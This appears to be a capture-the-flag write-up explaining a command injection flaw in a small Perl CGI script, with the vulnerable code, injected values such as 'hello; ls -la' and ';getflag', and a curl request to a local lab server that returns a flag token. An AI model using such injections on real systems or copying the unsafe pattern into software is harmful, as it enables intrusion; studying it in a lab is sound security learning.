# Command Injection

## perl script for webserver (cgi)

```
sub x {
  $y = $_[0];
  print `echo $y 2>&1`;
}
x(param("x"));
```

## What's happening?

the script takes user input from x parameter
and assigns it to $y

Because this will be interpreted by a shell so with `;, &&, | or backticks`, we can inject some command.

## examples

We tried to inject few commands to this if this works : `x=hello; ls -la`

## Exploits

Then we tried to execute the `getflag` command by running `curl --get --data-urlencode "x=;getflag" "http://localhost:4747/level04.pl"`
This command works and returns the flag.

## Results

We get this result: `Check flag.Here is your token : ne2searoevaevoem4ov4ar8ap`
